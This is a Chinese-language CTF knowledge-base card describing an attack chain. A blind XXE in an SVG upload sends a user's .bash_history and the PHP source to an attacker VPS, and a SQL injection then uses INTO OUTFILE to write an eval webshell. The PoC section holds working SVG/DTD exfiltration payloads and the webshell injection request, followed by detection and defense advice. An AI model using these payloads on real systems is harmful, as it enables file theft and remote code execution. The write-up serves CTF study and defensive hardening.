---
id: ctf-web-svg-xxe-history-source-sqli-outfile-shell
title: SVG 盲 XXE 读 .bash_history 与源码定位隐藏服务，再打源码中的 SQL 注入 INTO OUTFILE 写 shell
type: scenario
domain: ctf
path: ctf/web
technique: svg-xxe-recon-source-leak-sqli-outfile
tags:
- ctf
- web
- xxe
- svg
- blind-xxe
- oob
- source-disclosure
- sqli
- into-outfile
- webshell
- recon
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V997
  verified_at: '2026-11-21T20:15:35+08:00'
  notes: 已对照原文与全部 20 张图核对：图 11 test.dtd 返回 Unauthorized type、图 12 svg 加载成功；图 13 外带 GET /?base64 为 .bash_history 内容；原文据此得到 cd /app 与 php -S 0.0.0.0:8080；/app/index.php 源码与 id 拼接 SQL、UNION SELECT INTO OUTFILE 写 /app/shell.php、读取 H3re_1s_y0ur_f14g.php 的描述与卡片一致（SQLi 写 shell 与读 flag 原文仅文字、无截图，卡片 medium 合理）。卡片 PoC 在原文 payload 基础上补了闭合与 -- -，属可执行化整理。未实跑。
url: /docs/ctf/web/ctf-web-svg-xxe-history-source-sqli-outfile-shell/
draft: false
kb_aliases:
- SVG 盲 XXE 信息收集
- XXE 读 bash_history
- XXE 源码泄露转 SQL 注入
- INTO OUTFILE 写 webshell
- php -S 隐藏服务
---

## 一句话结论

在某 CTF 题中，上传点只接受 SVG 且服务端会解析其中的 XML，可用 SVG 盲 XXE 外带 `/home/r1ck/.bash_history`，从中发现 `/app` 下另起了 `php -S 0.0.0.0:8080`；再用同一 XXE 读出 `/app/index.php` 源码，发现 `id` 参数直接拼接的 SQL 查询，最后用 `UNION SELECT ... INTO OUTFILE` 写入 webshell，读取同目录 flag——把「XXE 文件读取」当作信息收集跳板，串联出第二处 SQL 注入。

## 原理

- **SVG 是 XML**：上传点按文件内容/类型只放行 svg，服务端随后用 XML 解析器处理；在 SVG 的 DOCTYPE 中引用攻击者远程 DTD，即可读取本地文件并以 HTTP 请求外带（盲 XXE OOB）。
- **用 XXE 做信息收集**：除了 flag，优先读 `/home/<user>/.bash_history`、`/app/index.php` 等；`.bash_history` 暴露了在 `/app` 目录执行 `php -S 0.0.0.0:8080` 的启动命令，说明存在一个未直接暴露的第二个 Web 服务，源码路径也可推断。
- **源码二次审计**：读出的 `index.php` 使用 `mysql_query("select * from user where id='$id'")`，`id` 直接拼接，存在联合注入；MySQL 进程用户对 `/app` 可写时可用 `INTO OUTFILE` 落盘 webshell。
- **链式价值**：XXE 本身只给文件读取，但读到的历史命令/源码扩大了攻击面；CTF 中常把 flag/凭据放在第二服务的数据库或文件里，单纯读常见 flag 路径会失败。

## 触发条件

- 上传点允许 SVG 且服务端解析 SVG 的 XML（本例非 svg 返回 `Unauthorized type!`）。
- 服务端 XML 解析器允许 DOCTYPE/外部参数实体，且可出网访问攻击者 DTD 与监听端口（或另有回显通道）。
- 通过 XXE 可读到目标用户家目录与 Web 目录源码（进程权限可读）。
- 发现的第二服务存在 SQL 注入，且数据库账号有 FILE 权限、`secure_file_priv` 允许写入目标目录（INTO OUTFILE 条件）。

## 利用步骤

1. 确认上传点类型限制：上传普通文件返回 `Unauthorized type!`，上传 svg 成功。
2. 构造 SVG + 远程 DTD，外带 `/home/r1ck/.bash_history` 的 base64 内容：
   - DTD：`<!ENTITY % show SYSTEM "php://filter/convert.base64-encode/resource=file:///home/r1ck/.bash_history">`
     `<!ENTITY % data "<!ENTITY res SYSTEM 'http://<vps>:<port>/?%show;'>">`
   - SVG：`<!DOCTYPE foo [ <!ELEMENT svg ANY> <!ENTITY % remote SYSTEM "http://<vps>/xxe.dtd"> %remote;%data; ]><svg>&res;</svg>`
3. 解码外带内容，得到 `cd /app; php -S 0.0.0.0:8080`，确认 8080 上的隐藏服务与 `/app` 目录。
4. 用同样方法外带 `/app/index.php` 源码，发现 `id` 参数拼接 SQL。
5. 对 8080 服务发起联合注入写文件（列数按源码 `select * from user` 调整，示例为 3 列）：
   `?id=1' union select 1,'<?php eval($_REQUEST[a]);?>',3 into outfile '/app/shell.php'-- -`
6. 访问 `/app/shell.php`（或通过 8080 服务路径）连接 webshell，读取同目录 `H3re_1s_y0ur_f14g.php` 取得 flag。

## PoC

```xml
<!-- xxe.svg -->
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
  <!ELEMENT svg ANY >
  <!ENTITY % remote SYSTEM "http://<vps>/xxe.dtd" >
%remote;%data;
]>
<svg height="100" width="1000">&res;</svg>
```

```text
# xxe.dtd
<!ENTITY % show SYSTEM "php://filter/convert.base64-encode/resource=file:///home/r1ck/.bash_history" >
<!ENTITY % data "<!ENTITY res SYSTEM 'http://<vps>:<port>/?%show;'>">
```

```text
# 读出的 .bash_history 关键内容
cd /app
php -S 0.0.0.0:8080
```

```text
# /app/index.php 中的注入点
$sql = "select * from user where id='$id'";
# 利用（3 列）
GET /?id=1' union select 1,'<?php eval($_REQUEST[a]);?>',3 into outfile '/app/shell.php'-- -
```

## 变体与关联

- SVG 上传 XXE 的基础形态与有回显读文件见 [[web-generic-xxe-svg-upload-inband-file-read]]；盲 XXE OOB 通用链见 [[web-generic-xxe-oob-exfil]]；本卡重点在「XXE 读历史/源码 → 发现隐藏服务 → 二次 SQL 注入写 shell」的链式信息收集。
- 同类二次利用：读 `.bash_history`、`.zsh_history`、部署脚本、`/proc/self/cmdline`、环境变量文件，都可能泄露启动命令、路径、凭据或隐藏端口。
- SQL 注入写文件条件与替代见其它 `INTO OUTFILE`/`--os-shell` 卡；写入目录需为 MySQL 进程可写且 `secure_file_priv` 允许，失败时改用日志写入或其它丢文件原语。
- 其它「XXE 读源码后转二次漏洞」的 CTF 链可复用同一方法：先枚举常见路径（`/app`、`/var/www`、`/home/*`），再按源码逐点利用。

## 检测与防御

- 检测：SVG 上传内容含 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM "http`；服务端进程对 `/home/*/.bash_history`、`WEB-INF`、源码目录的异常读取；目标发起外部 DNS/HTTP 请求。
- 防御：SVG/XML 解析禁用 DOCTYPE 与外部实体；SVG 上传后重编码为安全位图或隔离解析；Web 目录与源码目录对 Web 进程最小权限，避免历史文件可读；SQL 使用参数化查询；数据库账号禁用 FILE 权限并设置 `secure_file_priv`。
- 加固：不要把 `php -S` 等调试服务留在生产目录；历史命令文件不应保留敏感路径/凭据。
